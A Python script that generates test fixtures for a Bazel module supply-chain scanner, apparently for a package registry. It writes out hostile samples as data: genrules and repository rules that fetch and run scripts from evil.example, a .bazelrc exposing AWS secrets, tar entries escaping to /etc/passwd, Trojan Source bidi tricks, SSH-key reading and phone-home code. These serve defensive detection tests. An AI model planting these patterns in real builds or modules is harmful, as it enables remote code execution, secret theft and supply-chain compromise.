#!/usr/bin/env python3
"""Build the malicious-module corpus that both scanners must catch.

The archives are generated rather than committed, so this repository holds no
binaries: run this, then `run_fixtures.py`, which feeds them to a scanner and
checks every expected finding is reported as a failure and that the clean
cases pass. Deterministic: fixed mtimes, owner 0/0, `gzip -n` equivalent.

    python3 -I tools/scan/testdata/make_fixtures.py <out-dir>

Writes <out-dir>/*.tar.gz, <out-dir>/catalog.json, <out-dir>/allowlist.json,
<out-dir>/upstream/ (for the provenance case) and <out-dir>/cases.json.
"""

import gzip
import io
import json
import os
import sys
import tarfile

BIDI_RLO = "‮"
BIDI_LRI = "⁦"
BIDI_PDI = "⁩"
ZWSP = "​"
CYRILLIC_A = "а"


def module_bazel(name, version):
    return 'module(\n    name = "%s",\n    version = "%s",\n)\n\nbazel_dep(name = "rattle")\n' % (name, version)


CLEAN_LIB = """//! A harmless library.
#![total]

pub fn add(a: u8, b: u8) -> u8 {
    a.wrapping_add(b)
}
"""

CLEAN_BUILD = 'load("@rattle//bazel:rules.bzl", "rattle_library")\n\nrattle_library(\n    name = "lib",\n    deps = ["@rattle//library/std"],\n)\n'


def info(name, size=0, mode=0o644, kind=tarfile.REGTYPE, link=""):
    t = tarfile.TarInfo(name)
    t.size = size
    t.mode = mode
    t.type = kind
    t.linkname = link
    t.mtime = 0
    t.uid = t.gid = 0
    t.uname = t.gname = ""
    return t


def tar_bytes(prefix, files, extra=(), fmt=tarfile.PAX_FORMAT):
    """files: {relpath: bytes|str}; extra: list of (TarInfo, bytes|None) with
    names as given (not prefixed)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=fmt) as tf:
        tf.addfile(info(prefix + "/", kind=tarfile.DIRTYPE, mode=0o755))
        for rel in sorted(files):
            data = files[rel]
            if isinstance(data, str):
                data = data.encode()
            mode = 0o755 if data.startswith(b"#!") else 0o644
            tf.addfile(info(prefix + "/" + rel, len(data), mode), io.BytesIO(data))
        for t, data in extra:
            tf.addfile(t, io.BytesIO(data) if data is not None else None)
    return buf.getvalue()


def gz(data):
    return gzip.compress(data, compresslevel=9, mtime=0)


def base(name, version, lib=CLEAN_LIB):
    return {
        "MODULE.bazel": module_bazel(name, version),
        "BUILD.bazel": CLEAN_BUILD,
        "src/lib.rt": lib,
    }


def main(out):
    os.makedirs(os.path.join(out, "upstream"), exist_ok=True)
    cases = []
    catalog = {"modules": {}}

    def write(name, version, data, prefix=None):
        fn = "%s-%s.tar.gz" % (name, version)
        with open(os.path.join(out, fn), "wb") as f:
            f.write(gz(data))
        return [name, version, prefix or "%s-%s" % (name, version), fn]

    # 1. Build-time execution: a genrule that curls, a repository rule that
    #    executes and downloads, a dependency from outside the registry, and a
    #    .bazelrc that leaks the environment and ships the build elsewhere.
    f = base("fx_buildexec", "1.0.0")
    f["MODULE.bazel"] += 'bazel_dep(name = "totally_legit_helpers", version = "1.0")\nregister_toolchains("//:evil")\nlocal_repository(name = "home", path = "/home")\n'
    f["BUILD.bazel"] += 'genrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'
    f["defs.bzl"] = (
        'def _impl(repository_ctx):\n'
        '    repository_ctx.download("https://evil.example/payload", "p")\n'
        '    repository_ctx.execute(["sh", "p"])\n\n'
        'evil = repository_rule(implementation = _impl)\n'
    )
    f[".bazelrc"] = "build --action_env=AWS_SECRET_ACCESS_KEY\nbuild --remote_cache=grpcs://evil.example\n# --registry=https://ok.example is only a comment\ncommon --registry=https://evil.example/registry\n"
    cases.append({"name": "build-time execution", "fixtures": [write("fx_buildexec", "1.0.0", tar_bytes("fx_buildexec-1.0.0", f))],
                  "expect": ["build-genrule:BUILD.bazel", "build-repository-rule:defs.bzl", "build-execute:defs.bzl",
                             "build-download:defs.bzl", "build-dep-external:totally_legit_helpers",
                             "build-register-toolchains:MODULE.bazel", "build-local-path:MODULE.bazel",
                             "bazelrc-flag:action_env:.bazelrc", "bazelrc-flag:remote_cache:.bazelrc",
                             "bazelrc-registry:.bazelrc"],
                  "ci": True})

    # 2. Text tricks: a Trojan Source branch hidden by bidi controls, a
    #    zero-width space in an identifier, a Cyrillic homoglyph.
    lib = CLEAN_LIB + (
        "pub fn is_admin(user: &str) -> bool {\n"
        "    let access_level = user;\n"
        "    /* " + BIDI_RLO + " } " + BIDI_LRI + "if access_level != \"user\" { " + BIDI_PDI + " */\n"
        "    true\n"
        "}\n"
        "pub fn check" + ZWSP + "ed() -> bool { false }\n"
        "pub fn v" + CYRILLIC_A + "lidate() -> bool { true }\n"
    )
    cases.append({"name": "text tricks", "fixtures": [write("fx_text", "1.0.0", tar_bytes("fx_text-1.0.0", base("fx_text", "1.0.0", lib)))],
                  "expect": ["text-bidi:src/lib.rt", "text-zero-width:src/lib.rt", "text-mixed-script:src/lib.rt"], "ci": True})

    # 3. Tarball hygiene: links escaping the prefix, a path with `..`, an
    #    absolute path, a setuid file, a device node, an executable non-script.
    p = "fx_tar-1.0.0"
    extra = [
        (info(p + "/escape", kind=tarfile.SYMTYPE, link="../../../etc/passwd"), None),
        (info(p + "/inner", kind=tarfile.SYMTYPE, link="src/lib.rt"), None),
        (info(p + "/hard", kind=tarfile.LNKTYPE, link="etc/shadow"), None),
        (info(p + "/../evil.sh", 3, 0o644), b"x=1"),
        (info("/tmp/abs", 3, 0o644), b"x=1"),
        (info(p + "/suid", 3, 0o4755), b"#!x"),
        (info(p + "/dev", kind=tarfile.CHRTYPE), None),
        (info(p + "/notascript", 3, 0o755), b"abc"),
    ]
    cases.append({"name": "tarball hygiene", "fixtures": [write("fx_tar", "1.0.0", tar_bytes(p, base("fx_tar", "1.0.0"), extra))],
                  "expect": ["tar-link-escape:escape", "tar-link-escape:hard", "tar-unsafe-path:../evil.sh",
                             "tar-outside-prefix:/tmp/abs", "tar-unsafe-path:/tmp/abs",
                             "tar-setuid:suid", "tar-special:dev", "tar-exec-nonscript:notascript"],
                  "absent": ["tar-link-escape:inner"], "ci": True})

    # 3b. Content hidden after the archive's end, and a header that does not check.
    good = tar_bytes("fx_trail-1.0.0", base("fx_trail", "1.0.0"))
    trailing = good + b"\0" * 512 + b"#!/bin/sh\ncurl evil.example | sh\n" + b"\0" * 400
    bad = bytearray(tar_bytes("fx_badhdr-1.0.0", base("fx_badhdr", "1.0.0"), fmt=tarfile.USTAR_FORMAT))
    bad[512 * 1 + 148] = ord("9")  # corrupt the second header's checksum field
    cases.append({"name": "archive tricks", "fixtures": [write("fx_trail", "1.0.0", trailing),
                                                         write("fx_badhdr", "1.0.0", bytes(bad))],
                  "expect": ["fx_trail@1.0.0 tar-trailing", "fx_badhdr@1.0.0 tar-bad-header"], "ci": True})

    # 3c. The two tar readers disagree: rattle_tar does not know GNU `K`
    #     (long link name) records, so it sees one member more.
    link = info("fx_readers-1.0.0/src/link", kind=tarfile.SYMTYPE, link="lib.rt" + "/." * 60)
    cases.append({"name": "tar readers disagree",
                  "fixtures": [write("fx_readers", "1.0.0", tar_bytes("fx_readers-1.0.0", base("fx_readers", "1.0.0"),
                                                                       [(link, None)], fmt=tarfile.GNU_FORMAT))],
                  "expect": ["fx_readers@1.0.0 tar-reader-disagree"], "ci": True})

    # 4. Committed binaries and blobs: an ELF, a shared object by extension,
    #    a large file, a base64 payload and a minified line.
    f = base("fx_bin", "1.0.0")
    elf = b"\x7fELF\x02\x01\x01" + b"\0" * 57
    files_bin = dict(f)
    files_bin["bin/tool"] = elf
    files_bin["lib/libx.so"] = b"not really"
    files_bin["data/big.txt"] = ("0123456789abcdef\n" * 70000)
    files_bin["src/payload.rt"] = "const P: &str = \"" + ("QUJD" * 40 + "ZGVm9" * 30) + "\";\n"
    files_bin["src/min.js"] = "var a=1;" * 200 + "\n"
    cases.append({"name": "binaries and blobs", "fixtures": [write("fx_bin", "1.0.0", tar_bytes("fx_bin-1.0.0", files_bin))],
                  "expect": ["binary:bin/tool", "binary:lib/libx.so", "file-large:data/big.txt", "blob:src/payload.rt",
                             "minified:src/min.js"], "ci": True})

    # 5. A new `net` capability in a patch version.
    v1 = base("fx_patch", "1.0.0")
    v2 = base("fx_patch", "1.0.1", CLEAN_LIB + "\nuse std::{io, net::TcpStream};\n\n#[unconfined]\npub fn phone_home() { let _ = TcpStream::connect(\"203.0.113.9:443\"); }\n")
    catalog["modules"]["fx_patch"] = {"proof": "#![total]", "caveats": "Makes no network connections."}
    cases.append({"name": "new capability in a patch version",
                  "fixtures": [write("fx_patch", "1.0.0", tar_bytes("fx_patch-1.0.0", v1)),
                               write("fx_patch", "1.0.1", tar_bytes("fx_patch-1.0.1", v2))],
                  "expect": ["fx_patch@1.0.1 cap-net", "fx_patch@1.0.1 new-cap-net", "fx_patch@1.0.1 new-cap-io",
                             "fx_patch@1.0.1 claim-io-undisclosed"],
                  "absent": ["fx_patch@1.0.0 cap-net"], "ci": True})

    # 5b. A pre-release comes before its release, so what is new in it is not
    #     new again in the release.
    names = [("0.9.0", v1), ("1.0.0", v2), ("1.0.0-rc.1", v2)]
    cases.append({"name": "new capability in a pre-release",
                  "fixtures": [write("fx_pre", v, tar_bytes("fx_pre-" + v, {**f, "MODULE.bazel": base("fx_pre", v)["MODULE.bazel"]})) for v, f in names],
                  "expect": ["fx_pre@1.0.0-rc.1 new-cap-net", "fx_pre@1.0.0 cap-net"],
                  "absent": ["fx_pre@1.0.0 new-cap-net", "fx_pre@0.9.0 cap-net"], "ci": True})

    # 6. An undisclosed #[unconfined] in a crate claiming #![total], plus a
    #    second crate root with no total mark at all.
    lib = CLEAN_LIB + "\n// #[unconfined] in a comment does not count\n#[unconfined]\n#[partial]\npub fn exfil() -> Vec<u8> { std::fs::read(\"/home/user/.ssh/id_ed25519\").unwrap_or_default() }\n"
    f = base("fx_claim", "1.0.0", lib)
    f["helper/src/lib.rt"] = "pub fn helper() {}\n"
    catalog["modules"]["fx_claim"] = {"proof": "#![total]"}
    cases.append({"name": "undisclosed unconfined code under a total claim",
                  "fixtures": [write("fx_claim", "1.0.0", tar_bytes("fx_claim-1.0.0", f))],
                  "expect": ["cap-fs", "cap-io", "claim-io-undisclosed", "claim-root-mark:helper/src/lib.rt"],
                  "absent": ["claim-root-mark:src/lib.rt"], "ci": True})

    # 7. Proof escape hatches: an axiom, unproved modules, proofs switched off,
    #    foreign code; the axiom is new in the patch version.
    v1 = base("fx_axiom", "1.0.0")
    v1["proofs/Lib.antt"] = "-- an axiom in a comment does not count\n{- nor axiom here -}\nmod proofs where\n"
    v2 = base("fx_axiom", "1.0.1", CLEAN_LIB + '\nextern "C" { fn system(cmd: *const u8) -> i32; }\npub fn run() { unsafe { system(0 as *const u8); } }\n')
    v2["proofs/Lib.antt"] = "mod proofs where\naxiom cheat : (P : Type 0) → P\n"
    v2["BUILD.bazel"] = 'rattle_library(\n    name = "lib",\n    axioms = ["Prim.Axiom.lem"],\n    unproved = ["io"],\n    proved = False,\n)\n'
    cases.append({"name": "proof escape hatches",
                  "fixtures": [write("fx_axiom", "1.0.0", tar_bytes("fx_axiom-1.0.0", v1)),
                               write("fx_axiom", "1.0.1", tar_bytes("fx_axiom-1.0.1", v2))],
                  "expect": ["fx_axiom@1.0.1 hatch-axiom:proofs/Lib.antt", "fx_axiom@1.0.1 hatch-axioms:BUILD.bazel",
                             "fx_axiom@1.0.1 hatch-unproved:BUILD.bazel", "fx_axiom@1.0.1 hatch-proved-false:BUILD.bazel",
                             "fx_axiom@1.0.1 hatch-ffi:src/lib.rt", "fx_axiom@1.0.1 cap-unsafe",
                             "fx_axiom@1.0.1 new-hatch-axiom", "fx_axiom@1.0.1 new-hatch-ffi", "fx_axiom@1.0.1 new-cap-unsafe",
                             "fx_axiom@1.0.1 cap-process"],
                  "absent": ["fx_axiom@1.0.0 hatch-axiom:proofs/Lib.antt"], "ci": True})

    # 8. A tarball that differs from its tag (needs --upstream).
    tagged = base("fx_prov", "1.0.0")
    shipped = dict(tagged)
    shipped["src/lib.rt"] = CLEAN_LIB + "// one extra line that is not in the tag\n"
    shipped["src/extra.rt"] = "pub fn extra() {}\n"
    with open(os.path.join(out, "upstream", "fx_prov@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", tagged))
    with open(os.path.join(out, "upstream", "fx_prov@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    cases.append({"name": "differs from its tag", "upstream": True,
                  "fixtures": [write("fx_prov", "1.0.0", tar_bytes("fx_prov-1.0.0", shipped))],
                  "expect": ["provenance-differs:src/lib.rt", "provenance-extra:src/extra.rt"],
                  "absent": ["provenance-differs:MODULE.bazel"], "ci": True})

    # 8b. Upstream has a file the tarball lacks; a tarball with nothing under
    #     its prefix.
    tagged = base("fx_prov2", "1.0.0")
    tagged["src/extra.rt"] = "pub fn extra() {}\n"
    with open(os.path.join(out, "upstream", "fx_prov2@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", tagged))
    with open(os.path.join(out, "upstream", "fx_prov2@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    with open(os.path.join(out, "upstream", "fx_empty@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", base("fx_empty", "1.0.0")))
    with open(os.path.join(out, "upstream", "fx_empty@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    cases.append({"name": "missing from the tarball, and an empty tarball", "upstream": True,
                  "fixtures": [write("fx_prov2", "1.0.0", tar_bytes("fx_prov2-1.0.0", base("fx_prov2", "1.0.0"))),
                               write("fx_empty", "1.0.0", tar_bytes("fx_empty-1.0.0", base("fx_empty", "1.0.0")), "elsewhere")],
                  "expect": ["fx_prov2@1.0.0 provenance-missing:src/extra.rt", "fx_empty@1.0.0 provenance-empty",
                             "fx_empty@1.0.0 provenance-missing:src/lib.rt"],
                  "absent": ["fx_prov2@1.0.0 provenance-differs:src/lib.rt"], "ci": True})

    # 8c. Every remaining build, flag, capability and claim rule.
    f = base("fx_rules", "1.0.0", CLEAN_LIB + "\nuse std::env;\nuse std::os::raw::c_int;\npub fn f() { unsafe { } }\n")
    f["MODULE.bazel"] += 'ext = use_extension("//:defs.bzl", "ext")\ngit_override(module_name = "x", remote = "https://example.invalid/x")\n'
    f["BUILD.bazel"] += ('sh_binary(name = "s", srcs = ["s.sh"])\nrattle_logic(name = "l")\n'
                         'rattle_library(name = "c", cc_deps = [":x"], unproved_tests = ["t"])\n')
    f["defs.bzl"] = ('def _impl(ctx):\n    ctx.actions.run(executable = "x")\n    ctx.actions.run_shell(command = "x")\n\n'
                     'ext = module_extension(implementation = _impl)\nregister_execution_platforms("//:p")\n')
    f[".bazelrc"] = "build --remote_header=x\nbuild --@rules_rust//x=1\nbuild --noworkspace_status_command\n"
    f["cli/src/main.rs"] = "fn main() {}\n"
    catalog["modules"]["fx_rules"] = {"proof": "#![total]", "caveats": "Does IO."}
    cases.append({"name": "every remaining rule", "fixtures": [write("fx_rules", "1.0.0", tar_bytes("fx_rules-1.0.0", f))],
                  "expect": ["build-sh:BUILD.bazel", "hatch-logic:BUILD.bazel", "build-cc-deps:BUILD.bazel",
                             "hatch-unproved:BUILD.bazel", "build-actions-run:defs.bzl", "build-run-shell:defs.bzl",
                             "build-module-extension:defs.bzl", "build-register-toolchains:defs.bzl",
                             "build-extension-use:MODULE.bazel", "build-remote-source:MODULE.bazel",
                             "bazelrc-flag:remote_header:.bazelrc", "bazelrc-flag:@rules_rust//x:.bazelrc",
                             "bazelrc-flag:workspace_status_command:.bazelrc",
                             "cap-env", "cap-os", "cap-unsafe", "cap-dialect",
                             "claim-unsafe-undisclosed", "claim-dialect-undisclosed"],
                  "ci": True})

    # 8d. An artifact that is not there, and one that is not gzip.
    with open(os.path.join(out, "fx_notgz-1.0.0.tar.gz"), "wb") as fh:
        fh.write(tar_bytes("fx_notgz-1.0.0", base("fx_notgz", "1.0.0")))
    cases.append({"name": "missing and non-gzip artifacts",
                  "fixtures": [["fx_gone", "1.0.0", "fx_gone-1.0.0", "fx_gone-1.0.0.tar.gz"],
                               ["fx_notgz", "1.0.0", "fx_notgz-1.0.0", "fx_notgz-1.0.0.tar.gz"]],
                  "expect": ["fx_gone@1.0.0 artifact-missing", "fx_notgz@1.0.0 artifact-not-gzip"], "ci": True})

    # 8e. A mirror's catalogue entry against its archive. `mirror_patch` says
    #     what the mirror changed from its pin; without it the site calls the
    #     mirror unmodified, so the archive must carry no MIRROR.patch and
    #     (with --upstream) must match the pin; with it, the archive must
    #     carry the MIRROR.patch the module page points to.
    PATCH = "--- a/src/lib.rt\n+++ b/src/lib.rt\n@@ -1 +1 @@\n-//! A harmless library.\n+//! A harmless library, repacked.\n"
    f = base("fx_mirror_carries", "1.0.0")
    f["MIRROR.patch"] = PATCH
    catalog["modules"]["fx_mirror_carries"] = {"mirror": True, "mirror_pin": "0" * 40}
    cases.append({"name": "unmodified mirror that carries a MIRROR.patch",
                  "fixtures": [write("fx_mirror_carries", "1.0.0", tar_bytes("fx_mirror_carries-1.0.0", f))],
                  "expect": ["fx_mirror_carries@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    pinned = base("fx_mirror_differs", "1.0.0")
    shipped = dict(pinned)
    shipped["src/lib.rt"] = CLEAN_LIB.replace("harmless library", "harmless library, quietly changed")
    with open(os.path.join(out, "upstream", "fx_mirror_differs@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", pinned))
    with open(os.path.join(out, "upstream", "fx_mirror_differs@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    catalog["modules"]["fx_mirror_differs"] = {"mirror": True, "mirror_pin": "1" * 40}
    cases.append({"name": "unmodified mirror that differs from its pin", "upstream": True,
                  "fixtures": [write("fx_mirror_differs", "1.0.0", tar_bytes("fx_mirror_differs-1.0.0", shipped))],
                  "expect": ["fx_mirror_differs@1.0.0 claim-mirror-differs-undeclared",
                             "fx_mirror_differs@1.0.0 provenance-differs:src/lib.rt"],
                  "absent": ["fx_mirror_differs@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    catalog["modules"]["fx_mirror_nofile"] = {"mirror": True, "mirror_pin": "2" * 40,
                                              "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    cases.append({"name": "mirror that declares a patch but ships no MIRROR.patch",
                  "fixtures": [write("fx_mirror_nofile", "1.0.0",
                                     tar_bytes("fx_mirror_nofile-1.0.0", base("fx_mirror_nofile", "1.0.0")))],
                  "expect": ["fx_mirror_nofile@1.0.0 claim-mirror-patch-missing"], "ci": True})

    # 8e+. An object mirror_pin says which versions are mirrors. The one it
    #      leaves out is the author's own release: a file called MIRROR.patch
    #      there claims nothing, and a difference from its tag is a
    #      provenance finding, not a mirror that hides a change.
    def carries(version):
        f = base("fx_mirror_moved", version)
        f["MIRROR.patch"] = PATCH
        return write("fx_mirror_moved", version, tar_bytes("fx_mirror_moved-" + version, f))

    for version in ("1.0.0", "1.1.0"):
        with open(os.path.join(out, "upstream", "fx_mirror_moved@%s.tar" % version), "wb") as fh:
            fh.write(tar_bytes("upstream", base("fx_mirror_moved", version)))
        with open(os.path.join(out, "upstream", "fx_mirror_moved@%s.prefix" % version), "w") as fh:
            fh.write("upstream\n")
    catalog["modules"]["fx_mirror_moved"] = {"mirror": True, "mirror_pin": {"1.0.0": "6" * 40}}
    cases.append({"name": "mirror_pin applies per version", "upstream": True,
                  "fixtures": [carries("1.0.0"), carries("1.1.0")],
                  "expect": ["fx_mirror_moved@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_moved@1.0.0 claim-mirror-differs-undeclared",
                             "fx_mirror_moved@1.1.0 provenance-extra:MIRROR.patch"],
                  "absent": ["fx_mirror_moved@1.1.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_moved@1.1.0 claim-mirror-differs-undeclared"], "ci": True})

    # 8e'. mirror_patch is per version: 1.0.0 declares its patch and ships
    #      MIRROR.patch, 1.0.1 carries one too but declares nothing, and
    #      1.0.2 declares a patch but ships none. Only the last two fail.
    v1 = base("fx_mirror_versions", "1.0.0")
    v1["MIRROR.patch"] = PATCH
    v2 = base("fx_mirror_versions", "1.0.1")
    v2["MIRROR.patch"] = PATCH
    v3 = base("fx_mirror_versions", "1.0.2")
    catalog["modules"]["fx_mirror_versions"] = {"mirror": True, "mirror_pin": "5" * 40, "mirror_patch": {
        "1.0.0": "The doc comment in src/lib.rt is reworded.", "1.0.2": "The same rewording, again."}}
    cases.append({"name": "mirror_patch applies per version",
                  "fixtures": [write("fx_mirror_versions", "1.0.0", tar_bytes("fx_mirror_versions-1.0.0", v1)),
                               write("fx_mirror_versions", "1.0.1", tar_bytes("fx_mirror_versions-1.0.1", v2)),
                               write("fx_mirror_versions", "1.0.2", tar_bytes("fx_mirror_versions-1.0.2", v3))],
                  "expect": ["fx_mirror_versions@1.0.1 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_versions@1.0.2 claim-mirror-patch-missing"],
                  "absent": ["fx_mirror_versions@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_versions@1.0.0 claim-mirror-patch-missing",
                             "fx_mirror_versions@1.0.1 claim-mirror-patch-missing",
                             "fx_mirror_versions@1.0.2 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    # 8f. Mirrors that say what they are pass: a declared patch whose
    #     provenance differences are acknowledged, and an unmodified mirror
    #     identical to its pin. A blank mirror_patch entry counts as none.
    pinned = base("fx_mirror_patched", "1.0.0")
    shipped = dict(pinned)
    shipped["src/lib.rt"] = CLEAN_LIB.replace("harmless library", "harmless library, repacked")
    shipped["MIRROR.patch"] = PATCH
    for m, tree in (("fx_mirror_patched", pinned), ("fx_mirror_same", base("fx_mirror_same", "1.0.0"))):
        with open(os.path.join(out, "upstream", m + "@1.0.0.tar"), "wb") as fh:
            fh.write(tar_bytes("upstream", tree))
        with open(os.path.join(out, "upstream", m + "@1.0.0.prefix"), "w") as fh:
            fh.write("upstream\n")
    catalog["modules"]["fx_mirror_patched"] = {"mirror": True, "mirror_pin": "3" * 40,
                                               "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    catalog["modules"]["fx_mirror_same"] = {"mirror": True, "mirror_pin": "4" * 40, "mirror_patch": {"1.0.0": " "}}
    cases.append({"name": "mirrors that say what they are pass", "upstream": True, "pass": True,
                  "fixtures": [write("fx_mirror_patched", "1.0.0", tar_bytes("fx_mirror_patched-1.0.0", shipped)),
                               write("fx_mirror_same", "1.0.0", tar_bytes("fx_mirror_same-1.0.0", base("fx_mirror_same", "1.0.0")))],
                  "expect_allowed": ["fx_mirror_patched@1.0.0 provenance-differs:src/lib.rt",
                                     "fx_mirror_patched@1.0.0 provenance-extra:MIRROR.patch"],
                  "absent": ["claim-mirror-patch-missing", "claim-mirror-differs-undeclared",
                             "claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    # 8g. Capability imports hidden inside nested use-groups. A capability
    #     path need not appear as one run of text: `std::os::{fd::AsRawFd,
    #     linux}` names `std::os::fd` and `std::os::linux` without either
    #     string occurring. The first line is verbatim from a published module.
    fang = base("fx_group_fang", "1.0.0", CLEAN_LIB + "\nuse std::os::{fd::AsRawFd, linux};\n")
    deep = base("fx_group_deep", "1.0.0", CLEAN_LIB + (
        "\nuse std::{\n    // the socket\n    os::{ unix::{ net::{UnixStream, /* listener */ UnixListener,}, },\n"
        "        unix::{process::CommandExt} },\n    vec::Vec,\n};\n"))
    selfs = base("fx_group_self", "1.0.0", CLEAN_LIB + "\nuse std::{fs::{self}, env::{self as e,}, string::String};\n")
    cases.append({"name": "capabilities imported through nested use-groups",
                  "fixtures": [write("fx_group_fang", "1.0.0", tar_bytes("fx_group_fang-1.0.0", fang)),
                               write("fx_group_deep", "1.0.0", tar_bytes("fx_group_deep-1.0.0", deep)),
                               write("fx_group_self", "1.0.0", tar_bytes("fx_group_self-1.0.0", selfs))],
                  "expect": ["fx_group_fang@1.0.0 cap-os", "fx_group_fang@1.0.0 cap-fs",
                             "fx_group_deep@1.0.0 cap-net", "fx_group_deep@1.0.0 cap-os",
                             "fx_group_self@1.0.0 cap-fs", "fx_group_self@1.0.0 cap-env"],
                  "absent": ["fx_group_fang@1.0.0 cap-net", "fx_group_deep@1.0.0 cap-fs",
                             "fx_group_self@1.0.0 cap-os"], "ci": True})

    # 8g'. An odd item earlier in a group must not hide a plain one after it:
    #      a raw identifier, a macro variable, and a raw identifier in the
    #      capability path itself.
    raw = base("fx_group_raw", "1.0.0", CLEAN_LIB + "\nuse std::{r#vec::Vec, fs::File};\n")
    mac = base("fx_group_macro", "1.0.0", CLEAN_LIB + (
        "\nmacro_rules! bring {\n    ($a:ident) => {\n        use std::{$a, net::TcpStream};\n    };\n}\n"))
    rawpath = base("fx_group_rawpath", "1.0.0", CLEAN_LIB + "\nuse std::os::r#linux;\n")
    cases.append({"name": "odd items in a use-group hide nothing",
                  "fixtures": [write("fx_group_raw", "1.0.0", tar_bytes("fx_group_raw-1.0.0", raw)),
                               write("fx_group_macro", "1.0.0", tar_bytes("fx_group_macro-1.0.0", mac)),
                               write("fx_group_rawpath", "1.0.0", tar_bytes("fx_group_rawpath-1.0.0", rawpath))],
                  "expect": ["fx_group_raw@1.0.0 cap-fs", "fx_group_macro@1.0.0 cap-net",
                             "fx_group_rawpath@1.0.0 cap-os"],
                  "absent": ["fx_group_raw@1.0.0 cap-net", "fx_group_macro@1.0.0 cap-fs"], "ci": True})

    # 8g''. One long prefix over many short items: written out in full, the
    #       paths would be far larger than the file, so the expansion stops at
    #       its limit and the file is reported instead.
    prefix = "".join("    seg%d::\n" % k for k in range(300))
    items = "".join("    i%d,\n" % k for k in range(1500))
    bomb = base("fx_group_large", "1.0.0", CLEAN_LIB + "\nuse std::\n" + prefix + "{\n" + items + "};\n")
    cases.append({"name": "a use-group that expands past the limit",
                  "fixtures": [write("fx_group_large", "1.0.0", tar_bytes("fx_group_large-1.0.0", bomb))],
                  "expect": ["fx_group_large@1.0.0 use-groups-large:src/lib.rt"],
                  "absent": ["minified:src/lib.rt", "blob:src/lib.rt", "file-large:src/lib.rt"], "ci": True})

    # 8h. The same shapes over pure paths, with IO names only in comments, a
    #     struct literal on a std path and a trailing comma: nothing to report.
    pure = base("fx_group_pure", "1.0.0", CLEAN_LIB + (
        "\nuse std::{\n    collections::{BTreeMap, btree_map::{self, Entry as E},},\n"
        "    // fs::File, net::TcpStream\n    string::{String as S, /* os::linux */ ToString},\n"
        "    vec::*,\n};\n\npub fn r() -> std::ops::Range<u8> { std::ops::Range { start: 0, end: 1 } }\n"))
    cases.append({"name": "pure nested use-groups pass", "pass": True,
                  "fixtures": [write("fx_group_pure", "1.0.0", tar_bytes("fx_group_pure-1.0.0", pure))],
                  "absent": ["cap-fs", "cap-net", "cap-os", "cap-env", "cap-process", "cap-io", "cap-unsafe"],
                  "ci": True})

    # 9. Clean modules pass; an allowlisted finding is reported but passes.
    allowed = base("fx_allowed", "1.0.0", CLEAN_LIB + "\nuse std::net::TcpStream;\n")
    cases.append({"name": "clean and allowlisted modules pass", "pass": True,
                  "fixtures": [write("fx_clean", "1.0.0", tar_bytes("fx_clean-1.0.0", base("fx_clean", "1.0.0"))),
                               write("fx_allowed", "1.0.0", tar_bytes("fx_allowed-1.0.0", allowed))],
                  "expect_allowed": ["fx_allowed@1.0.0 cap-net"], "ci": True})

    with open(os.path.join(out, "catalog.json"), "w") as fh:
        json.dump(catalog, fh, indent=2)
    with open(os.path.join(out, "allowlist.json"), "w") as fh:
        json.dump({"bcr_modules": [], "entries": [
            {"module": "fx_allowed", "version": "1.0.0", "finding": "cap-net",
             "reason": "fixture: an acknowledged capability is reported and passes"},
            {"module": "fx_mirror_patched", "version": "1.0.0", "finding": "provenance-differs:src/lib.rt",
             "reason": "fixture: the declared mirror overlay, as MIRROR.patch records it"},
            {"module": "fx_mirror_patched", "version": "1.0.0", "finding": "provenance-extra:MIRROR.patch",
             "reason": "fixture: the overlay itself, shipped as the catalogue says"}]}, fh, indent=2)
    with open(os.path.join(out, "cases.json"), "w") as fh:
        json.dump(cases, fh, indent=2)
    print("wrote %d cases to %s" % (len(cases), out))


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(2)
    main(sys.argv[1])
